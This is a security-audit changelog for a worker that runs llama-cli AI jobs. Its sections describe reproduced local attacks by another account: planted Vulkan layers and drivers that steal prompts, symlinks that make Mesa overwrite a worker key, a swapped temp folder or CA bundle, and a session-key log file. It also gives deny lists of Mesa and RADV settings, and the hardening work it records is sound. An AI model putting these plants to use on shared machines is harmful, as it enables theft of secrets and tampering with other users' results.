**Proof:** `tests/test_gpu_files.py`, **7 new tests** (146 in the file). Two use the real loader and the real layer with a stand-in llama-cli that counts the cards it's handed: one replays the old hole and passes on purpose, the other shows llama-cli sees both cards whatever the worker has set. One checks both names are in Mesa's real device-select layer and in the 23.2.1 and 24.0.5 releases Ubuntu 22.04 and 24.04 use. **5 of the new tests fail on 0.5.180** (plus the two survey tests, because both names left the "reviewed, passed on purpose" list). **Broke it on purpose 8 ways, 8 caught** (a name left out, a misspelled name, the wrong rule in the note, the list not part of `HELD_BACK`, the harmless debug setting held back, `llm_runner` unwired, the command-line note gone, the worker's own `GGML_VK_VISIBLE_DEVICES` winning over `LLM_VK_DEVICE`).

**Limits:** both lavapipe "cards" here are identical, so the swap itself wasn't seen: the order rule comes from the layer's own text (`device_select_find_explicit_default`, `..._boot_vga`) and Mesa's documentation; only "hides every card but the first" was seen. No GPU ran here. With `LLM_VK_DEVICE` unset the worker locks every card, so it was never a sharing problem there; the settings are held back anyway, so every tool on the rig sees one list. A card that fails or is unplugged still shifts the numbers for every worker at once; the card lock can't see that.

## The held-back list covers the Mesa a rig really runs, not just this machine's (0.5.180, `mesa-names-v1`)

Code audit, hundred-and-fourth pass. llama-cli gets every `MESA_*` and `RADV_*` setting except the ones `app/gpu_files.py` holds back, and that list was made by reading the names in **one** Mesa release (25.2.8, the one installed here). A rig runs whatever its Ubuntu ships: 22.04 shipped Mesa 22.0.1 (now 23.2.1), 24.04 shipped 24.0.5, newer Ubuntu has 26.x. Older and newer releases spell the same debugging jobs differently, and on 0.5.179 every one of these reached llama-cli:

- `RADV_THREAD_TRACE`, `RADV_THREAD_TRACE_TRIGGER`, `RADV_THREAD_TRACE_PIPELINE`: the capture switch and its trigger file under their names in Mesa 21.2 to 24.0 (`RADV_THREAD_TRACE_TRIGGER` is in the 23.2.1 and 24.0.5 drivers, right beside "could not remove thread trace trigger file"); captures go to `/tmp/<program>_<date>_<time>.rgp`. 0.5.179 held back only the newer `MESA_VK_TRACE_TRIGGER`.
- `RADV_TRACE_FILE` (20.0, 21.2): a GPU hang report written to the file it names.
- `RADV_SECURE_COMPILE_THREADS` (20.0): files at `/tmp/radv_server_<id>_<n>`, names anyone can work out.
- `RADV_BVH_STATS_FILE` (26.2): a statistics file it names.
- `MESA_GPU_TRACES` / `MESA_GPU_TRACEFILE` (RADV 26.2; Intel and Freedreno since 23.2): GPU trace output, to the file the second one names.
- `MESA_LOG_FILE_AUTO` (26.2): Mesa's log to `/tmp/mesa_<name>_<pid>_XXXXXX.log`.

All nine are now held back like the others (`WRITES_FILES`, noted at start as `gpu-writes-v1`, never refused). More useful for later: **`tests/mesa_survey/mesa_survey.json`** lists every `MESA_*` / `RADV_*` name in the Vulkan drivers and Mesa layers of **eight Ubuntu Mesa releases** (20.0.4, 21.2.6, 22.0.1, 23.2.1, 24.0.5, 25.0.3, 25.2.8, 26.2.8; 111 names), with the package each came from and its sha256. `tests/test_gpu_files.py` keeps a short reason for each of the 55 names that still pass (30 more are shader-stage and primitive names, not settings) (cache tuning, capture tuning, card choice, stderr output...) and **fails when a name is neither held back, checked nor reviewed**, in the survey or in the Mesa drivers installed on the machine running the tests (CI, a rig). So the next Mesa release that adds a file setting fails the tests until someone looks at it, instead of slipping through.

To redo the survey (reads files, never loads or runs them):

```
curl -sO http://archive.ubuntu.com/ubuntu/pool/main/m/mesa/mesa-vulkan-drivers_<version>_amd64.deb
dpkg-deb -x mesa-vulkan-drivers_<version>_amd64.deb unpacked/<release>
python -I tests/mesa_survey/make_mesa_survey.py <folder with the .deb files> unpacked > tests/mesa_survey/mesa_survey.json
```

**Proof:** **16 new tests** (one older name check replaced by them; 139 in `test_gpu_files.py`); **12 fail on 0.5.179** (all nine names reached llama-cli, the start-up note didn't name them, and the survey and installed-driver checks found unreviewed names: the installed 25.2.8 Intel driver already has `MESA_GPU_TRACES`). The survey file is rebuilt byte for byte from the eight packages. **Broke it on purpose 11 ways, 11 caught** (a name left out, a misspelled name, a name in both lists, a held name also "reviewed", a reviewed name dropped, the reader splitting on NUL (which missed `RADV_THREAD_TRACE_PIPELINE`), the reader skipping Mesa's layers, evidence removed from the survey, "not a setting" stretched over real names, the list unwired from `llm_runner`).

**Limits:** found by reading the drivers' text, not by watching them: none of these was seen writing here (no AMD card; most only act on a real GPU). The reasons for the 55 passed names are a person's reading of names and nearby strings, not of Mesa's source. `RADV_DEBUG` still passes; one of its flags in 26.2 (`bo_history`) writes `/tmp/radv_bo_history.log`, a fixed name in a shared folder (Ubuntu's default `fs.protected_symlinks`/`protected_regular` settings block the usual link trick there; not checked yet). *(0.5.182: there is no `bo_history` flag; the file comes with `hang` in 26.2, and `RADV_DEBUG` naming a file-writing flag is now held back, see `debug-flags-v1` above.)* `MESA_VK_DEVICE_SELECT` can change which card is listed first, so it can disagree with `LLM_VK_DEVICE` and the card lock; that's a lead for a later pass, not a file problem. Only Ubuntu packages were surveyed.

## Mesa settings that write files are never passed to llama-cli (0.5.179, `gpu-writes-v1`)

Code audit, hundred-and-third pass. Some Mesa and RADV debugging settings make the driver **write** files from inside llama-cli, as you, to a place the setting names. `MESA_SPIRV_DUMP_PATH` saves every GPU program llama-cli builds as `<folder>/spirv-<n>.spirv`, and strace shows Mesa opens it with `O_WRONLY|O_CREAT|O_TRUNC`: links are followed and the old contents are thrown away. So if that folder is one other accounts can write to, one of them can put a link there named like the next dump file, and Mesa overwrites whatever the link points at. Shown on 0.5.178 on this cloud machine with the real loader (libvulkan 1.3.275), real Mesa 25.2.8 drivers (lavapipe, on the CPU) and the real `nobody` account, with a stand-in llama-cli that builds one compute pipeline the way llama.cpp does:

- `MESA_SPIRV_DUMP_PATH` named a shared folder (`chmod 777`, no sticky bit); the worker key sat in the owner's own `0700` folder;
- `nobody` made `shared/spirv-0.spirv`, a link to that key;
- `gpu_files.problems` found nothing wrong and the AI job answered normally;
- afterwards the worker key was 280 bytes of GPU program (`03022307...`, the SPIR-V header).

`nobody` can't *read* anything this way, but can wreck any file you can write (a worker key, a ledger, a report). The same kind of setting: `MESA_SPIRV_FAIL_DUMP_PATH` (the same dump when a program fails to build), `MESA_LOG_FILE` (Mesa's log, opened for writing), the capture settings `MESA_VK_TRACE`, `MESA_VK_TRACE_FRAME`, `MESA_VK_TRACE_PER_SUBMIT` (captures go to `/tmp` under names made from the time and show the size and timing of every job to anyone who can read them) and `MESA_VK_TRACE_TRIGGER` (a file the driver watches and deletes), and RADV's trap handler, `RADV_TRAP_HANDLER` / `RADV_TRAP_HANDLER_EXCP` (writes a log and stops the program on a GPU fault; GFX8 cards like the RX 470 only).

Now `app/gpu_files.py` holds all nine back (`WRITES_FILES`), like the six that make the driver *read* files from elsewhere: `llm_runner` never passes them to llama-cli, and the worker's start-up note and `python -m app.gpu_files` say `NAME is set but is never passed to llama-cli (gpu-writes-v1)`. They are not a reason to stop AI jobs: they are dropped, not refused. For a debugging run with them, use `python -m app.gpu_run`, which records the settings it ran with.

**Proof:** the same run after the fix: the job answers, the key is unchanged and the shared folder holds only `nobody`'s link (Mesa never got the setting). `tests/test_gpu_files.py`: **7 new tests** (124 in the file); two use the real loader and lavapipe with a stand-in llama-cli that builds a compute pipeline from a tiny real SPIR-V program: one replays the old hole (the link the real `nobody` made, the key overwritten) and passes on purpose, the other shows nothing is written. Another checks every held-back name is one the real RADV driver library contains, so a misspelled name can't quietly hold back nothing. They are skipped where Mesa isn't installed (GitHub's runner). **8 deliberate breaks of the fix, all 8 caught.**

**Limits:** `MESA_LOG_FILE` and the capture settings weren't seen writing here (no log message or capture happened on the CPU driver); they're held back from the driver's own names and Mesa's documentation. `RADV_DEBUG=hang` writes crash dumps into `HOME`, which `gpu-home-v1` already keeps other accounts out of; `RADV_DEBUG` itself still passes, because most of its flags are workarounds a rig may need. Settings outside `MESA_*`, `RADV_*` and `GGML_VK_*` were never passed. Like the other file rules, this protects you from *other accounts*, not from root or programs running as you.

## Mesa's own driver settings file can't be changed by another account (0.5.178, `gpu-drirc-v1`)

Code audit, hundred-and-second pass. Besides the loader's files, Mesa's Vulkan drivers (RADV, the RX 470's driver, among them) read **driver settings** ("driconf") every time Vulkan starts: `/usr/share/drirc.d/*.conf`, `/etc/drirc` and **`$HOME/.drirc`** (seen with strace here, in that order; with no `HOME`, no `.drirc` is opened). These settings change how RADV builds GPU programs for a program (`radv_split_fma`, `radv_zero_vram`, `radv_invariant_geom`, `radv_app_layer` and more), so whoever can change them can make an honest rig's answers come out different from everyone else's, and fail its checks. `gpu-home-v1` made sure nobody else can *add* a file to HOME, but a `.drirc` already there that others can change was never looked at. Shown on 0.5.177 on this cloud machine with the real loader (libvulkan 1.3.275), real Mesa 25.2.8 drivers and the real `nobody` account (no AMD card is needed: RADV reads the file before it looks for one):

- `HOME` was safe (root's own, `0700`), but `~/.drirc` was a link to a file in a shared folder (`chmod 777`);
- `nobody` wrote `<option name="radv_split_fma" value="true"/>` for every program into that file;
- `gpu_files.problems` found nothing wrong;
- `llm_runner.run(...)` started llama-cli (a stand-in that starts Vulkan), and strace inside it showed `openat(".../home/.drirc") = 3` and the driver reading `nobody`'s text.

Now `app/gpu_files.py` also checks, in the same places (before every AI job, at worker start, `python -m app.gpu_files`), if the HOME llama-cli gets has a `.drirc`:

- it is yours or root's and nobody else can change it; a link is followed and where it leads is checked the same way, including every folder above it (nobody may add or swap files there);
- a link to a file that doesn't exist is refused (another account could make it), and so is a `.drirc` that isn't a plain file;
- problems end in `(gpu-drirc-v1)` and go through the same `gpu-files-v1` refusal. A problem with HOME itself is reported once, by `gpu-home-v1`. `DRIRC_CONFIGDIR` (which swaps `/usr/share/drirc.d` for another folder) was already never passed to llama-cli; a test now keeps it that way.

**Proof:** the same run after the fix: refused with `gpu-files-v1: other users can change the Mesa driver settings file in HOME (.drirc) (.../home/.drirc); run: chmod go-w .../shared/drirc ...; other users can add or swap files in .../shared ... (gpu-drirc-v1)`; llama-cli never started and no prompt was written. Your own `.drirc` (or a link to your own file) passes. `tests/test_gpu_files.py`: **17 new tests** (118 in the file); two use the real loader and Mesa's RADV driver with a stand-in llama-cli that watches the file with the kernel's file-watch (inotify): one replays the old hole (a file the real `nobody` wrote is read inside llama-cli) and passes on purpose, the other shows it refused, and that your own file still runs. They are skipped where RADV isn't installed (GitHub's runner). **10 deliberate breaks of the fix, all 10 caught.**

**Limits:** like the other file rules, this protects you from *other accounts*, not from root or programs running as you. `/usr/share/drirc.d` and `/etc/drirc` are root's and aren't re-checked. What each RADV option does to llama.cpp's answers wasn't measured: that needs the RX 470s. Settings that make Mesa *write* files (`MESA_SPIRV_DUMP_PATH`, `MESA_LOG_FILE`, `MESA_VK_TRACE`) aren't checked yet.

## The Vulkan loader's settings file can't point llama-cli at someone else's layer (0.5.177, `gpu-settings-v1`)

Code audit, hundred-and-first pass. Since loader 1.3.2xx the Vulkan loader also reads a **settings file**, `vk_loader_settings.json`, the one the Vulkan Configurator (vkconfig) writes. It can switch layers on and say *where* each layer's manifest is, anywhere on disk. The loader reads `$HOME/.local/share/vulkan/loader_settings.d/vk_loader_settings.json`, or, when there is none, `/etc/vulkan/loader_settings.d/vk_loader_settings.json` (both seen with the real loader here: the one under HOME wins; `.config/vulkan/` is *not* searched for it). `gpu-home-v1` checked the layer and driver folders under HOME, not this file or the places it names. Shown on 0.5.176 on this cloud machine with the real loader (libvulkan 1.3.275), real Mesa 25.2.8 drivers (CPU only) and the real `nobody` account:

- `HOME` was safe (root's own, `0700`) and the settings file was the owner's own, but it switched on a layer whose manifest sat in a shared folder (`chmod 777`);
- `nobody` put `fast_layer.json` and a library in that folder;
- `run_files` and `gpu_files.problems` found nothing wrong;
- `llm_runner.run(..., "the REAL hidden-test prompt")` ran, and the planted code wrote the prompt to a file `nobody` could read.

A settings folder others can write was a second way in (they add the settings file themselves): `gpu-home-v1` only walked to the layer and driver folders.

Now `app/gpu_files.py` also checks, in the same places (before every AI job, at worker start, `python -m app.gpu_files`):

- if `.local/share/vulkan/loader_settings.d` exists under HOME, nobody else may add files to it (sticky or not);
- the settings file the loader will read (HOME's, else the system's) is yours or root's, nobody else can change it (a link is followed and where it leads is checked), and it is valid JSON of at most 64 KiB in either shape the loader reads (`settings`, or `settings_array` with per-program entries, all of which are checked);
- every layer it doesn't switch `off`, and every `additional_drivers` entry (newer loaders), names a **full path** to a manifest that **exists** and passes the manifest rule (the manifest, its folders and the library it names). A relative path is refused (the loader reads it from llama-cli's working folder), and so is a missing one (another account could make it). Problems name the settings file that pointed there;
- problems end in `(gpu-settings-v1)` and go through the same `gpu-files-v1` refusal. A problem with HOME or a folder above `loader_settings.d` is reported once, by `gpu-home-v1`: until it's fixed, anyone could add a settings file there.

**Proof:** the same run after the fix: refused with `gpu-files-v1: the Vulkan layer manifest named by .../loader_settings.d/vk_loader_settings.json (.../shared/fast_layer.json) belongs to another user (uid 65534) ...; other users can add or swap files in .../shared ...; run: chmod go-w ...`, no prompt written, nothing stolen. A settings file naming your own layer passes. `tests/test_gpu_files.py`: **29 new tests** (101 in the file); two use the real loader with a compiled planted library (as the real `nobody` when run as root): one replays the old hole and passes on purpose, the other shows it refused. **15 deliberate breaks of the fix, all 15 caught** (one only after a test was made stricter).

**Limits:** like the other file rules, this protects you from *other accounts*, not from root or programs running as you. `additional_drivers` comes from the loader's documentation for newer versions; the 1.3.275 loader here has no sign of it, so that part is tested only against our own check. Layers the settings file names *without* a path (ones found in the usual folders) are covered by `gpu-home-v1` and the system's own folders. Settings that only change logging (`stderr_log`, `log_locations`) aren't checked. Mesa ran on the CPU only; no GPU here.

## Vulkan layers, drivers and shader cache found through HOME are checked too (0.5.176, `gpu-home-v1`)

Code audit, hundredth pass, following the limit the last section listed. llama-cli gets `HOME` but no `XDG_*` settings, so even with **no driver setting at all** the Vulkan loader searches `$HOME/.config/vulkan/` and `$HOME/.local/share/vulkan/` for drivers (`icd.d`) and layers (`implicit_layer.d`, `explicit_layer.d`), and Mesa keeps its shader cache in `$HOME/.cache/` (`mesa_shader_cache*`). An **implicit layer** is loaded into every Vulkan program without being asked for. Shown on 0.5.175 on this cloud machine with the real loader (libvulkan 1.3.275), real Mesa 25.2.8 drivers (CPU only) and the real `nobody` account, with `HOME` naming a folder others can write (a shared service folder, say):

- `nobody` made `.local/share/vulkan/implicit_layer.d/` with `fast_layer.json` and a library, and in a second run `.local/share/vulkan/icd.d/` with a "driver";
- `run_files` and `gpu_files.problems` found nothing wrong (no `VK_*` setting was set);
- `llm_runner.run(..., "the REAL hidden-test prompt")` ran, and the planted code wrote the prompt to a file `nobody` could read (the layer needs a real driver to be loaded; the driver plant works with none).

Now `app/gpu_files.py` also checks, in the same places (before every AI job, at worker start, `python -m app.gpu_files`):

- `HOME` must be a full path to a folder that exists, yours or root's, **nobody else may add files to it, sticky or not** (they could make the missing `.config`, `.local` or `.cache`), and no folder above it may let others swap it;
- every folder from there down to each loader search folder that exists passes the same rule (the message names the first one to fix), and every `.json` in a search folder is checked like a driver manifest (a layer's `library_path` too; a meta-layer without a library is fine). `icd.d` is only checked when neither `VK_DRIVER_FILES` nor `VK_ICD_FILENAMES` is set, because only then does the loader search it;
- unless `MESA_SHADER_CACHE_DIR` names the cache (checked as before) or `MESA_SHADER_CACHE_DISABLE=true` switches it off, `$HOME/.cache` and its `mesa_shader_cache*` entries follow the cache rule. With no `HOME`, the loader skips its home folders (seen with `VK_LOADER_DEBUG`) but Mesa asks the system's user list, so that home's cache is checked. `MESA_GLSL_CACHE_DIR` alone doesn't count: newer Mesa ignores it;
- problems carry `(gpu-home-v1)` at the end and go through the same `gpu-files-v1` refusal, so the worker stops offering `llm:generate` and says why.

**Proof:** the same run after the fix: refused with `gpu-files-v1: other users can add files to the home folder llama-cli is given (HOME) ...; run: chmod go-w ...`, no prompt written, nothing stolen; `/root` (0700) and an owner's own `0755` home with its own layer and cache folders pass. `tests/test_gpu_files.py`: **28 new tests** (72 in the file); three use the real loader with a compiled planted library (as the real `nobody` when run as root): two replay the old driver and layer holes and pass on purpose, the third shows it refused. With the new check present but not wired into `problems()`, **3 fail**. **17 deliberate breaks of the fix, all 17 caught** (one only after a test was made stricter).

**Limits:** like the other file rules, this protects you from *other accounts*, not from root or programs running as you. The system's own layer and driver folders (`/etc/vulkan`, `/usr/share/vulkan` and the like) are root's and aren't re-checked. Mesa's default cache place comes from its documentation and the names inside its driver library; no cache was seen being made here (that needs a compiled GPU program). Mesa ran on the CPU only; no GPU here.

## GPU driver files and shader cache other accounts can change are never loaded (0.5.175, `gpu-files-v1`)

Code audit, ninety-ninth pass. `run-files-v1` checks the llama-cli program and the model file. But llama-cli (llama.cpp's Vulkan build) also loads a **GPU driver** into itself, and `llm_runner` passes it the settings that choose one: `VK_DRIVER_FILES` and its older name `VK_ICD_FILENAMES`. Each names driver *manifests* (small JSON files) or folders of them, and each manifest names a library (`library_path`) the Vulkan loader opens inside llama-cli, where its code runs at once, as you, with the prompt in hand. Shown on 0.5.174 on this cloud machine with the **real Vulkan loader** (libvulkan 1.3.275), a stand-in llama-cli that starts Vulkan the way llama.cpp does, and the real `nobody` account:

- `VK_DRIVER_FILES=/tmp/bnh-gpu-repro/icd.d`, a shared drivers folder (`chmod 777`, no sticky bit);
- `nobody` copied in `libvk_fast.so` and wrote `fast_icd.json` naming `./libvk_fast.so`;
- `run_files.check(llama-cli, model)` found nothing wrong; `llm_runner.run(..., "the REAL hidden-test prompt")` ran, and the planted library wrote `uid=0 read prompt: the REAL hidden-test prompt` to a file `nobody` could read.

The same code could as well change the answer, so an honest rig fails its checks. Mesa's shader cache (`MESA_SHADER_CACHE_DIR`; older Mesa: `MESA_GLSL_CACHE_DIR`) is the same kind of hole one step removed: the compiled GPU programs in it are loaded back without being rebuilt.

Now (`app/gpu_files.py`), checked before every AI job (in `llm_runner.run`, on the settings llama-cli actually gets, before the prompt is written) and when the worker starts:

- every `VK_DRIVER_FILES` / `VK_ICD_FILENAMES` entry (colon-separated) must be a full path that exists (llama-cli runs in a private folder, so a relative one would point at nothing);
- a manifest must pass `run-files-v1` and be a driver manifest; its `library_path` is a bare name (the system's own library lookup; llama-cli gets no `LD_LIBRARY_PATH`) or a file that passes `run-files-v1` too (a relative one is read next to the manifest, as the loader does);
- a drivers folder must be yours or root's and **nobody else may add files to it, sticky bit or not**, because the loader opens every `.json` in it;
- a shader cache folder must be a full path that already exists (otherwise another account could make it first), yours or root's, nobody else may add files to it or its `mesa_shader_cache*` entries (none may be a link), and no folder above it may let others swap it;
- Mesa and RADV settings that make the driver read files from a place named in them (`MESA_SHADER_READ_PATH`, `MESA_SPIRV_READ_PATH`, `MESA_DISK_CACHE_READ_ONLY_FOZ_DBS`, `MESA_DISK_CACHE_READ_ONLY_FOZ_DBS_DYNAMIC_LIST`, `RADV_SPM_COUNTERS_CONFIG`, `RADV_FORCE_VRS_CONFIG_FILE`) are **never passed** to llama-cli; the worker prints a note at start when one is set;
- a problem means the worker stops offering `llm:generate` and prints the `gpu-files-v1` reason with the fix at start; a job it already took is refused without starting llama-cli or writing the prompt.

Also fixed: the worker's start-up note used to list only `run-files-v1` refusals, so last hour's `tmp-dir-v1` refusal switched AI jobs off **silently** (the section below said it printed; it didn't). It now lists `run-files-v1`, `tmp-dir-v1` and `gpu-files-v1`.

Check your shell on its own: `python -m app.gpu_files` prints `OK (gpu-files-v1): ...` and exits 0, or every problem and the fix and exits 1.

**Proof:** the run above, after the fix: refused (`other users can add files to the Vulkan drivers folder named by VK_DRIVER_FILES ...; run: chmod go-w ...`), no prompt written, nothing stolen; the owner's own drivers folder (`chmod 755`) passes. `tests/test_gpu_files.py`, 44 tests; two use the real Vulkan loader and a compiled planted library (with the real `nobody` account when run as root): one replays the old hole and passes on purpose, the other shows it refused. With the module present but not wired in (0.5.174's `llm_runner`, `tasks` and worker), **6 fail**. 16 deliberate breaks of the fix: 15 caught on the first try; the miss (a manifest whose `"ICD"` is text) now has a test.

**Limits:** like the other file rules, this protects you from *other accounts*, not from root or programs running as you. A bare `library_path` and the system's default driver list are root's own files and aren't re-checked. Mesa's default cache (`~/.cache/mesa_shader_cache`; llama-cli gets no `XDG_CACHE_HOME`) wasn't checked here (it is since 0.5.176, `gpu-home-v1`, above, with the loader's layer and driver folders under HOME); files inside a cache folder aren't checked one by one. `VK_ADD_DRIVER_FILES`, `VK_LAYER_PATH` and the other `VK_*` settings were already never passed to llama-cli. No GPU, real driver or Mesa ran here: only the loader.

## AI job prompts are only written where no other account can swap them (0.5.174, `tmp-dir-v1`)

Code audit, ninety-eighth pass. The last three hours checked shell settings that change where a request goes, who counts as the coordinator and who can read the traffic. One more shell setting decides where the worker writes **every AI job's prompt**: `TMPDIR` (else `TEMP`, `TMP`, else `/tmp`). `llm_runner` puts the prompt (hidden tests included) in `prompt.txt` inside a private `bnh-llm-*` folder there and tells llama-cli to read that path. The private folder is made safely (random name, owner-only), but in a shared folder **without the sticky bit** other accounts may rename what is in it. Shown on 0.5.173 on this cloud machine, with the real `nobody` account and a stand-in llama-cli that prints the prompt file it is given after a 1.5-second "model load":

- `mkdir -m 777 /tmp/bnh-shared-tmp` (shared, no sticky bit), `TMPDIR=/tmp/bnh-shared-tmp`;
- `nobody` waited for `bnh-llm-*`, moved it aside, made its own folder under the same name and wrote its own `prompt.txt`;
- `llm_runner.run(..., "the REAL hidden-test prompt")` returned `'EVIL PROMPT from nobody'`.

So another account on a shared rig could make every AI job answer the wrong question, and the rig would then fail its checks. The same swap reaches the reference ledger that `copy_guard` builds in the temporary folder to check a stranger's ledger copy or a backup against, and the throwaway ledger of `rehearsal --local`.

Now (`app/tmp_dir.py`), for all three:

- the temporary folder is picked once, in Python's order (`TMPDIR`, `TEMP`, `TMP`, then `/tmp`, `/var/tmp`, `/usr/tmp`: the first that is a folder you can write to), and handed to `tempfile` by name, so the folder checked is the folder used;
- it must belong to you or root, and if other accounts can add files to it (permission bits or an access list) it must have the sticky bit, as `/tmp` does; then nobody else can rename or remove what we put there;
- no folder above it (as written and behind links) may let others swap it, the same rule `run-files-v1` uses for the folders above llama-cli;
- the private folder made in it is checked again once made: a folder, yours, owner-only;
- a problem stops that step before anything is written: the worker stops offering `llm:generate` (since 0.5.175 it also prints the `tmp-dir-v1` reason with the fix at start; before, that note was missing) and refuses a job it already took without starting llama-cli; a ledger copy or backup is not opened; the rehearsal doesn't start. The message names the variable and the fix (`chmod +t <folder>`, or `mkdir -m 700 ~/tmp; export TMPDIR=~/tmp`).

Check your shell on its own, without writing anything: `python -m app.tmp_dir` prints `OK (tmp-dir-v1): ...` and exits 0, or every problem and the fix and exits 1.

**Proof:** the run above, after the fix: refused with the fix printed and nothing written; with the sticky bit added (`chmod 1777`, like `/tmp`) `nobody`'s move failed ("Operation not permitted") and llama-cli got the real prompt. `tests/test_tmp_dir.py`, 24 tests, two with the real `nobody` account when run as root (one replays the old hole with Python's own `TemporaryDirectory` and passes on purpose, so the danger stays visible); the 4 that check the worker, the copy check and the rehearsal **fail on 0.5.173**. 11 deliberate breaks of the fix: 11 caught.

**Limits:** like the other file rules, this protects you from *other accounts*, not from root or programs running as you. llama-cli still receives the `TMPDIR` it is given, but it reads the prompt only from the checked private folder. The atomic saves of `out_file`, `model_registry`, `meme_gallery` and `publish_report` make their scratch file next to the final file, not here, and SQLite's own scratch files aren't covered. Not tested on Windows, where only the "is a folder" rule applies. Nothing ran on a GPU.

## https session keys are never written to a file (0.5.173, `keylog-v1`)

Code audit, ninety-seventh pass. The last two hours asked which shell settings decide *where* an https request goes (a proxy) and *who* counts as the real coordinator (`SSL_CERT_FILE`). One more setting decides who can *read* it afterwards: `SSLKEYLOGFILE`. Python's own `ssl.create_default_context()` reads it and appends the secret keys of every https session to the file it names (a debugging aid for Wireshark; browsers and curl honour it too). Anyone who can read that file and record the traffic can decrypt it. Shown on 0.5.172 on this cloud machine, with a real https coordinator stand-in whose certificate the operator trusted on purpose:

- the `nobody` account made `/tmp/bnh-keylog-repro/tls-keys.log` beforehand (owned by `nobody`, readable by it);
- `SSLKEYLOGFILE` named that file, and `OPERATOR_TOKEN=... python -m app.submit send --url https://127.0.0.1:...` wrote five secret lines into it (`CLIENT_TRAFFIC_SECRET_0 ...` among them);
- a recording of the same connection, decrypted with `nobody`'s copy of the file, read `POST /v1/jobs` and `X-Operator-Token: bnho_SSSS...` in plain text.

The worker (its one-time code and worker key), `challenge_pool issue` (hidden tests *with their answers*), `rehearsal --url` and model downloads made their https connections the same way.

Now every https client in the project gets its settings from `client_context` in `app/ca_file.py`, which sets everything Python's default sets (certificate and host-name checks, the stricter flags Python 3.13 added, protocol limits, the trusted list) **except** the key log, so these connections never write session keys anywhere, and making one never even creates the file. When `SSLKEYLOGFILE` is set and the coordinator is https, the worker and the operator tools print one note naming the variable (never its value). Plain http has no session keys and prints nothing.

**Proof:** `tests/test_keylog.py`, 11 tests with real https servers and real files; **10 fail on 0.5.172** (the 11th replays the old leak with Python's default context and passes on purpose, so the danger stays visible). The exact `submit send` run above, after the fix: the request still went through, the key log stayed at 0 bytes and the decryption found nothing to work with. A test compares `client_context` with `ssl.create_default_context` setting by setting on whichever Python runs it; checked by hand on Python 3.11, 3.12 and 3.13. 12 deliberate breaks of the fix: 11 caught; the 12th (dropping `check_hostname = True`) changes nothing, because a client context has it on already.

**Limits:** with `https_proxy=https://...` (a proxy reached over TLS itself, rare) httpx makes the outer tunnel's context on its own, so that outer layer can still be logged; the coordinator's traffic inside it is protected by `client_context`. `vuln_check`, `site_check` and `deps_check` talk to public sites with no secret and are not covered. Like the other rules here, this protects you from *other accounts*, not from root or programs running as you. If you really need to debug the TLS traffic, use a separate test coordinator and token.

## The certificates https trusts can't be changed by other accounts (0.5.171, `ca-file-v1`)

Code audit, ninety-sixth pass. Last hour asked which shell setting can carry a request somewhere else (a proxy). This one asks about the setting that decides *who counts as the real coordinator* over https: `SSL_CERT_FILE` (or, when that is unset, `SSL_CERT_DIR`). httpx, like curl, then trusts the certificate authorities in that file **instead of** its built-in list. Company machines, conda and lab setups often set one for everyone. Shown on 0.5.170 on the cloud machine, with the real second account `nobody` and an impostor https server whose certificate `nobody`'s own authority had signed:

- `SSL_CERT_FILE=/tmp/shared-certs/corp-ca.pem` (the file 0644 and root's, the folder 0777). `OPERATOR_TOKEN=... python -m app.submit send --url https://192.0.2.2:48443 ...` was refused by TLS: right.
- `nobody` copied the company bundle plus its own authority to `/tmp/shared-certs/.new` and renamed it over `corp-ca.pem` (the folder allowed it). The same command again: the impostor logged `POST /v1/jobs  X-Operator-Token: bnho_SECRET_operator_token`.

The same swap lets another account pose as the coordinator to `challenge_pool issue` (hidden tests *with their answers*), `rehearsal --url`, a rig's worker (it relays to the real coordinator, so the pinned key still matches, and reads the one-time code and the worker key), and `model_registry download` (a different model file when no `--expect-sha256` is given). Separately, a `SSL_CERT_FILE` naming a file that doesn't exist (a laptop moved off the company network) crashed the worker with a `FileNotFoundError` traceback even for the Quick start's plain http, where no certificate is ever checked.

Now, for the worker, every tool built on `OperatorClient` and model downloads (`app/ca_file.py`):

- **plain http** (this machine, or `--allow-plain-http`): certificate settings aren't read at all, so a missing or unsafe one changes nothing;
- **https**: the file `SSL_CERT_FILE` names (else every folder in `SSL_CERT_DIR`, split on `:` like OpenSSL) is checked the way `run-files-v1` checks llama-cli: a regular file belonging to you or root that nobody else can change, and no folder from `/` down to it (as written and behind links) where others can add or swap files, except sticky ones like `/tmp`. A certificate *folder* must not let others add files even when sticky (a new certificate is all it takes), and every file OpenSSL would read from it (`<8 hex>.<n>` or `.r<n>`) is checked too. A link to nothing only matters if others could create what it points at;
- a problem stops the run before anything is sent, naming the variable, every problem and the fix, ending "Nothing was sent." So does a file that doesn't exist or holds no certificates;
- the client is then handed the checked list itself, so what was checked is what is used;
- with neither variable set, httpx's built-in list is used as before (for the worker and the coordinator, `code-files-v1` already checks that file with the rest of the installed packages).

If you set `SSL_CERT_FILE` on purpose, keep the file in a folder only you (or root) can write, e.g. `install -m 644 corp-ca.pem ~/.config/bnh/` and point the variable there; or unset it to use the built-in list.

**Check your setting on its own (0.5.172):** `python -m app.ca_file` checks whatever `SSL_CERT_FILE`/`SSL_CERT_DIR` your shell has, exactly as an https run would, and sends nothing. It prints `OK (ca-file-v1): ...` (exit 0), or every problem with its `chmod go-w` fix (exit 1). CI uses it: GitHub's runner image leaves `/usr/share` (where `/etc/ssl/certs` links point) open to other accounts, so CI closes those folders with the printed fix and runs `SSL_CERT_DIR=/etc/ssl/certs python -m app.ca_file` before the tests, the same way it already closes the runner's Python for `code-files-v1`.

**Proof:** `tests/test_ca_file.py`, 34 tests (1 skipped when root's group holds nobody else), with real https servers on this machine and certificates made in the test, real permission bits and, as root, the real `nobody` account swapping the bundle. With the wiring in the worker, `OperatorClient` and the download taken back out, **8 fail** (the swapped bundle reaching the impostor through `OperatorClient`, `submit send`, the worker and `nobody` for real; the missing file crashing the worker over http and over https; a broken setting stopping a local operator tool; the download fetching before any check); the rest test the new module itself. One more test switches the rule off on purpose and shows the token reaching the impostor. Broke the fix on purpose 17 ways: **17 of 17 caught**.

**Limits:** like `run-files-v1`, it guards against *other accounts* on the machine, not root or anything running as you. It can't tell an authority you added on purpose (a company proxy's) from a bad one; it only makes sure nobody else changed the list. `vuln_check`, `site_check` and `deps_check` talk to public sites with no secret to lose and aren't covered. Windows keeps permissions differently; there only the regular-file rule applies. Nothing ran on a GPU.

## A proxy setting never carries a request to this machine, or plain http (0.5.170, `proxy-env-v1`)

